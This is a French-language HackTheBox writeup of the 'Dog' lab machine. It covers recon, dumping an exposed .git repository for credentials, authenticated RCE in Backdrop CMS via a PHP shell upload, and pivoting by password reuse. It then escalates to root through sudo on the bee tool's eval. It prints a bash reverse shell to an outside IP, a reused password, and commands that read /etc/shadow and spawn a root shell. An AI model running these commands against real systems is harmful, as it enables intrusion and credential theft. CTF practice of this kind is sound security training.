---
description: >-
  Dog HackTheBox Easy Linux machine writeup covering Extracting information from .git folder (information leakage), Authenticated remote code execution (CMS Backdrop), Pivoting (Password Reuse), and Sudo bee binary (Executing PHP Code) [privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Dog HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Dog" %}

{% hint style="warning" %}
**Skills:**

* Extracting information from .git folder (Information Leakage)
* Authenticated Remote Code Execution (CMS Backdrop)
* Pivoting (Password Reuse)
* Sudo bee binary (Executing PHP Code) \[Privilege Escalation]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (623).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (624).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.58 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (625).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap 22,80:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.11.58 -oN targeted 
```

<figure><img src="../../../.gitbook/assets/image (627).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (628).png" alt=""><figcaption></figcaption></figure>

Nous découvrons un répertoire **.git**, indiquant un potentiel dépôt Git accessible publiquement. Le site utilise le CMS **Backdrop**.

<figure><img src="../../../.gitbook/assets/image (629).png" alt=""><figcaption></figcaption></figure>

**Enumeration avec Gobuster**

```bash
gobuster dir -u http://10.10.11.58 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

Nous trouvons plusieurs répertoires intéressants, dont **.git**.

<figure><img src="../../../.gitbook/assets/image (630).png" alt=""><figcaption></figcaption></figure>

**Dump du dépôt Git**

Nous récupérons le contenu du dépôt avec :

```git
git-dumper http://10.10.11.58/.git .git
```

<figure><img src="../../../.gitbook/assets/image (631).png" alt=""><figcaption></figcaption></figure>

Nous trouvons un fichier **settings.php** contenant un mot de passe :

<figure><img src="../../../.gitbook/assets/image (632).png" alt=""><figcaption></figcaption></figure>

Nous effectuons une recherche sur les emails enregistrés avec :

```bash
find .git -type f -exec grep -E '@dog' {} +
```

Nous trouvons l'email suivant : **tiffany@dog.htb**.

<figure><img src="../../../.gitbook/assets/image (633).png" alt=""><figcaption></figcaption></figure>

## **Exploitation du CMS Backdrop (RCE)**

Nous utilisons les identifiants trouvés pour nous connecter au CMS.

<figure><img src="../../../.gitbook/assets/image (634).png" alt=""><figcaption></figcaption></figure>

**Recherche de vulnérabilités**

Avec **searchsploit**, nous identifions une faille RCE :

```bash
searchsploit -m php/webapps/52021.py
```

<figure><img src="../../../.gitbook/assets/image (635).png" alt=""><figcaption></figcaption></figure>

Nous exécutons l'exploit :

```bash
python3 52021.py http://10.10.11.58
```

Cela génère un fichier ZIP contenant un shell PHP.

<figure><img src="../../../.gitbook/assets/image (636).png" alt=""><figcaption></figcaption></figure>

Nous compressons ensuite le shell en **tar.gz** :

```bash
tar -czvf shell.tar.gz shell
```

<figure><img src="../../../.gitbook/assets/image (637).png" alt=""><figcaption></figcaption></figure>

Nous l'injectons via **admin / installer / manual**.

<figure><img src="../../../.gitbook/assets/image (638).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (639).png" alt=""><figcaption></figcaption></figure>

**Exécution des commandes**

Nous trouvons un dossier **modules/cmd/** contenant **cmd.php**

<figure><img src="../../../.gitbook/assets/image (640).png" alt=""><figcaption></figcaption></figure>

Nous permettant d'exécuter des commandes :

```bash
ifconfig 
```

<figure><img src="../../../.gitbook/assets/image (641).png" alt=""><figcaption></figcaption></figure>

### **Reverse Shell Backdrop CMS**

Nous ouvrons un listener sur le port 443 :

```bash
nc -nlvp 443 
```

Nous injectons un payload :

```bash
bash -c "bash -i >&/dev/tcp/10.10.14.81/443 0>&1"
```

<figure><img src="../../../.gitbook/assets/image (642).png" alt=""><figcaption></figcaption></figure>

Une fois connecté, nous stabilisons notre shell :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## **Escalade de privilèges**

### **Pivoting vers l'utilisateur johncusack**

Nous listons les utilisateurs ayant un shell Bash valide :

```bash
cat /etc/passwd | grep "/bash"
```

Nous trouvons **root, jobert et johncusack**.

<figure><img src="../../../.gitbook/assets/image (643).png" alt=""><figcaption></figcaption></figure>

Nous tentons une réutilisation des identifiants et obtenons un accès avec :

```bash
su johncusack
BackDropJ2024DS2024
```

<figure><img src="../../../.gitbook/assets/image (644).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (648).png" alt="" width="557"><figcaption></figcaption></figure>

### **Escalade de privilèges avec le binaire Bee**

Nous vérifions les privilèges sudo :

```bash
sudo -l
```

Nous pouvons exécuter **/usr/local/bin/bee** en tant que root.

<figure><img src="../../../.gitbook/assets/image (645).png" alt=""><figcaption></figcaption></figure>

**Analyse de Bee**

{% hint style="info" %}
Bee est un outil d'administration pour **Backdrop CMS**, similaire à **Drush** pour Drupal. Il permet l'exécution de diverses commandes.
{% endhint %}

`Usage: bee [global-options] [options] [arguments]`

<figure><img src="../../../.gitbook/assets/image (646).png" alt=""><figcaption></figcaption></figure>

Nous identifions l'option **eval**, qui permet d'exécuter du code PHP arbitraire.

<figure><img src="../../../.gitbook/assets/image (647).png" alt=""><figcaption></figcaption></figure>

**Lecture de /etc/shadow**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'echo shell_exec("cat /etc/shadow 2>&1");'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (649).png" alt=""><figcaption></figcaption></figure>

**Obtention d'un shell root**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'shell_exec("/bin/bash -p");'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (650).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (651).png" alt="" width="398"><figcaption></figcaption></figure>
